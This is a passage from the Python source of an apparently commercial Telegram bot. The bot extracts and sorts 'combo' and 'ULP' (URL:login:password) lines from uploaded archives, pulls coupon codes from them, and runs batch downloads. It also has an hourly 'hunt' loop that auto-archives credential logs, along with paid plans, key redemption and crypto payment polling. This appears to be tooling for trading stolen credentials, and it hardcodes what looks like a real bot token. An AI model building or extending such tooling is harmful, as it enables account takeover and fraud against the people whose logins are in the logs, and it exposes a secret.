    """Advance to the next file in the batch, or finish if the queue is empty."""
    queue = ctx.user_data.get("batch_queue", [])
    if queue:
        next_url = queue.pop(0)
        ctx.user_data["batch_queue"]    = queue
        ctx.user_data["batch_current"] += 1
        await _download_and_show_batch_file(msg, ctx, next_url)
    else:
        await msg.reply_text("✅ Batch complete — all files processed.")
        _reset(ctx)


async def _extract_archive_and_show_menu(msg, ctx: ContextTypes.DEFAULT_TYPE):
    """Extract archive into lines, store in user_data, show domain menu."""
    fpath    = ctx.user_data.get("file_path")
    fname    = ctx.user_data.get("file_name", "archive")
    password = ctx.user_data.get("archive_pass")
    tmp      = ctx.user_data.get("tmp_dir")

    extract_dir = os.path.join(tmp, "extracted")
    os.makedirs(extract_dir, exist_ok=True)

    await ctx.bot.send_chat_action(msg.chat.id, ChatAction.TYPING)
    try:
        txt_paths = await asyncio.to_thread(arc_extract, fpath, extract_dir, password)
    except Exception as e:
        await msg.reply_text(f"❌ Archive extraction failed: {e}")
        if _in_batch(ctx):
            await _batch_advance(msg, ctx)
        else:
            _reset(ctx)
        return

    lines = await asyncio.to_thread(read_txt_lines, txt_paths)
    if not lines:
        await msg.reply_text("⚠️ No combo lines found in archive.")
        if _in_batch(ctx):
            await _batch_advance(msg, ctx)
        else:
            _reset(ctx)
        return

    # coupons mode
    if ctx.user_data.pop("want_coupons", False):
        codes = await asyncio.to_thread(extract_coupons, lines)
        if not codes:
            await msg.reply_text("🎟️ No coupon/promo codes found.")
        else:
            out = "\n".join(codes)
            path = os.path.join(ctx.user_data.get("tmp_dir") or "/tmp", "coupons.txt")
            open(path, "w", encoding="utf-8").write(out + "\n")
            await msg.reply_document(
                document=open(path, "rb"),
                filename="coupons.txt",
                caption=f"🎟️ {len(codes):,} coupon/promo codes",
            )
        if _in_batch(ctx):
            await _batch_advance(msg, ctx)
        else:
            _reset(ctx)
        return

    # logs_ulp mode → dump full ULP immediately
    if ctx.user_data.pop("logs_ulp", False):
        full_ln = True
        ctx.user_data["combo_mode"] = "full"
        await _extract_with_progress(msg, ctx, lines, "ALL", full_ln, fname)
        if _in_batch(ctx):
            await _batch_advance(msg, ctx)
        else:
            _reset(ctx)
        return

    ctx.user_data["lines"]  = lines
    ctx.user_data["source"] = "txt"

    # Preserve batch_info if batch is active
    batch_info = None
    queue = ctx.user_data.get("batch_queue")
    if queue is not None:
        current = ctx.user_data.get("batch_current", 1)
        total   = ctx.user_data.get("batch_total", 1)
        batch_info = {"current": current, "total": total}

    await _show_domain_menu(msg, ctx, lines, fname, batch_info=batch_info)


# ── Error handler ─────────────────────────────────────────────────────────────

async def on_error(update: object, ctx: ContextTypes.DEFAULT_TYPE):
    from telegram.error import Conflict
    if isinstance(ctx.error, Conflict):
        logger.debug("getUpdates 409 Conflict — another instance briefly held the slot, retrying…")
        return
    if isinstance(ctx.error, BadRequest):
        msg = str(ctx.error).lower()
        if "too old" in msg or "query id is invalid" in msg or "query is too old" in msg:
            logger.debug("Ignoring expired callback: %s", ctx.error)
            return
        if "message is not modified" in msg:
            return
    if isinstance(ctx.error, (NetworkError, TimedOut)):
        # Transient API/network blip — the request just didn't go
        # through and a manual retry works. Log only: no bug report,
        # and don't try to *send* one while the network is down.
        logger.warning("transient network error (no bug report): %s",
                       str(ctx.error)[:200])
        return
    logger.error("Unhandled error", exc_info=ctx.error)
    # Report every bug to the owner/admins so nothing goes unnoticed.
    try:
        import traceback
        tb = "".join(traceback.format_exception(type(ctx.error), ctx.error,
                                                ctx.error.__traceback__))[-1200:]
        uid = ""
        if isinstance(update, Update) and update.effective_user:
            uid = f" (user <code>{update.effective_user.id}</code>)"
        await _notify_admins(ctx.bot,
            f"{e('shield')} <b>Bug report</b>{uid}\n<pre>{esc(tb)}</pre>")
    except Exception:
        pass


# ── Main ──────────────────────────────────────────────────────────────────────

def main():
    token = os.environ.get("TELEGRAM_BOT_TOKEN", "8612257727:AAH1S2xtrHzjMwcKL9Tjm50wVzOTouND784")
    if not token:
        raise RuntimeError("TELEGRAM_BOT_TOKEN not set")

    # Persistence — recover from corrupt pickle (common after crash/redeploy)
    import os as _os
    state_path = _os.environ.get("BOT_STATE_PATH", "/tmp/bot_state.pkl")
    persistence = None
    for _try in range(2):
        try:
            persistence = PicklePersistence(filepath=state_path)
            # force load early so we catch unpickle errors before polling
            import asyncio as _asyncio
            async def _probe():
                await persistence.get_user_data()
            try:
                _asyncio.get_event_loop().run_until_complete(_probe())
            except RuntimeError:
                # no running loop — probe via sync load if available
                if hasattr(persistence, "_load_singlefile"):
                    try:
                        persistence._load_singlefile()
                    except Exception as _e:
                        raise TypeError(str(_e)) from _e
            break
        except Exception as _pe:
            logger.warning("Persistence load failed (%s) — resetting %s", _pe, state_path)
            try:
                _os.remove(state_path)
            except FileNotFoundError:
                pass
            except Exception:
                pass
            persistence = None
    if persistence is None:
        try:
            persistence = PicklePersistence(filepath=state_path)
        except Exception:
            persistence = None

    builder = ApplicationBuilder().token(token).concurrent_updates(True)
    if persistence is not None:
        builder = builder.persistence(persistence)
    app = builder.build()

    app.add_handler(CommandHandler("start",       cmd_start))
    app.add_handler(CommandHandler("help",        cmd_help))
    app.add_handler(CommandHandler("genkey",      cmd_genkey))
    app.add_handler(CommandHandler("redeem",      cmd_redeem))
    app.add_handler(CommandHandler("keystats",    cmd_keystats))
    app.add_handler(CommandHandler("admin",       cmd_admin))
    app.add_handler(CommandHandler("give",        cmd_give))
    app.add_handler(CommandHandler("revoke",      cmd_revoke))
    app.add_handler(CommandHandler("buy",         cmd_buy))
    app.add_handler(CommandHandler("plans",       cmd_buy))
    app.add_handler(CommandHandler("plan",        cmd_plan))
    app.add_handler(CommandHandler("status",      cmd_plan))
    app.add_handler(CommandHandler("batch",       cmd_batch))
    app.add_handler(CommandHandler("batchfiles",  cmd_batchfiles))
    app.add_handler(CommandHandler("done",        cmd_done))
    app.add_handler(CommandHandler("combo_mode",  cmd_combo_mode))
    app.add_handler(CommandHandler("logs_ulp",    cmd_logs_ulp))
    app.add_handler(CommandHandler("coupons",     cmd_coupons))
    app.add_handler(CommandHandler("cancel",      cmd_cancel))
    app.add_handler(CommandHandler("login",       cmd_login))
    app.add_handler(CommandHandler("connect",     cmd_connect))
    app.add_handler(CommandHandler("logout",      cmd_logout))
    app.add_handler(CommandHandler("snipe",       cmd_snipe))
    app.add_handler(CommandHandler("sniper",      cmd_snipe))
    app.add_handler(CommandHandler("id",          cmd_id))
    app.add_handler(CommandHandler("ban",         cmd_ban))
    app.add_handler(CommandHandler("unban",       cmd_unban))
    app.add_handler(CommandHandler("dumps",        cmd_dumps))
    app.add_handler(CommandHandler("getdump",      cmd_getdump))
    app.add_handler(CommandHandler("hunt",         cmd_hunt))
    app.add_handler(CommandHandler("huntc",        cmd_huntc))
    app.add_handler(CommandHandler("huntlog",      cmd_huntlog))
    app.add_handler(CommandHandler("extract",      cmd_extract))
    app.add_handler(CommandHandler("lock",        cmd_lock))
    app.add_handler(CommandHandler("unlock",      cmd_unlock))
    app.add_handler(CommandHandler("broadcast",   cmd_broadcast))
    app.add_handler(CommandHandler("demo",        cmd_demo))
    app.add_handler(MessageHandler(filters.Document.ALL, on_document))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))
    app.add_handler(CallbackQueryHandler(on_callback))
    app.add_error_handler(on_error)

    async def post_init(application):
        from tg_downloader import warmup_client, set_bot_username
        from telegram.error import Conflict as TgConflict
        me = await application.bot.get_me()
        if me.username:
            set_bot_username(me.username)
            logger.info("Bot username set: @%s", me.username)
        asyncio.create_task(warmup_client())   # warm up MTProto in background
        asyncio.create_task(payment_poller(application))   # auto-activate crypto payments
        asyncio.create_task(auto_hunt_loop(application.bot))   # hourly ULP auto-archive
        try:
            import health
            asyncio.create_task(health.serve())   # HTTP health check when PORT is set
        except Exception as _h_exc:
            logger.warning("Health server not started: %s", _h_exc)

        # ── Detect orphaned parallel-download state files from a previous run ──
        try:
            from downloader import find_orphaned_states
            orphans = find_orphaned_states()
            if orphans:
                logger.info(
                    "Startup: found %d orphaned download(s) that can be resumed:",
                    len(orphans),
                )
                application.bot_data.setdefault("pending_resumes", {})
                _resume_counter = application.bot_data.get("_resume_counter", 0)
                for s in orphans:
                    fname = os.path.basename(s["fpath"])
                    ranges = s.get("ranges", [])
                    positions = s.get("chunk_positions", [])
                    already_bytes = sum(
                        positions[i] - ranges[i][0]
                        for i in range(min(len(ranges), len(positions)))
                    )
                    logger.info(
                        "  • %s — %d/%d bytes on disk (%s)",
                        fname,
                        already_bytes,
                        s["total"],
                        s["url"][:80],
                    )
                    uid     = s.get("user_id")
                    chat_id = s.get("chat_id")
                    if not uid or not chat_id:
                        logger.info("    ↳ No user_id/chat_id in state — cannot notify user.")
                        continue
                    # Register resumable entry in bot_data
                    _resume_counter += 1
                    key = str(_resume_counter)
                    application.bot_data["pending_resumes"][key] = {
                        "url":     s["url"],
                        "fpath":   s["fpath"],
                        "fname":   fname,
                        "total":   s["total"],
                        "user_id": uid,
                        "chat_id": chat_id,
                    }
                    pct = int(already_bytes * 100 / s["total"]) if s["total"] else 0
                    size_done = f"{already_bytes / 1_048_576:.1f} MB"
                    size_total = f"{s['total'] / 1_048_576:.1f} MB"
                    try:
                        await application.bot.send_message(
                            chat_id=chat_id,
                            text=(
                                f"⚡ *Download interrupted*\n\n"
                                f"📄 `{fname}`\n"
                                f"📊 Progress: {size_done} / {size_total} ({pct}%)\n\n"
                                f"The bot restarted before the download finished. "
                                f"Tap *Resume* to continue from where it left off — "
                                f"no re-downloading of already-fetched data."
                            ),
                            parse_mode=ParseMode.MARKDOWN,
                            reply_markup=InlineKeyboardMarkup([[
                                InlineKeyboardButton("▶️ Resume", callback_data=f"resume:{key}"),
                            ]]),
                        )
                        logger.info("    ↳ Notified user %d about orphaned %s", uid, fname)
                    except Exception as _notify_exc:
                        logger.warning(
                            "    ↳ Could not notify user %d: %s", uid, _notify_exc
                        )
                application.bot_data["_resume_counter"] = _resume_counter
            else:
                logger.info("Startup: no orphaned downloads found.")
        except Exception as _exc:
            logger.warning("Startup orphan-scan failed: %s", _exc)

        # Wait until any lingering getUpdates connection from a previous instance
        # has expired, so our polling loop starts without 409 conflicts.
        for _attempt in range(40):
            try:
                await application.bot.get_updates(timeout=0, limit=1)
                logger.info("Startup slot check OK — proceeding to poll")
                break
            except TgConflict:
                if _attempt == 0:
                    logger.info("Startup: old getUpdates connection still active, waiting…")
                await asyncio.sleep(2)
            except Exception:
                break   # non-conflict error — proceed anyway

    app.post_init = post_init
    logger.info("Bot starting…")
    app.run_polling(
        allowed_updates=Update.ALL_TYPES,
        drop_pending_updates=False,
        poll_interval=0.0,
        timeout=30,
    )


if __name__ == "__main__":
    main()
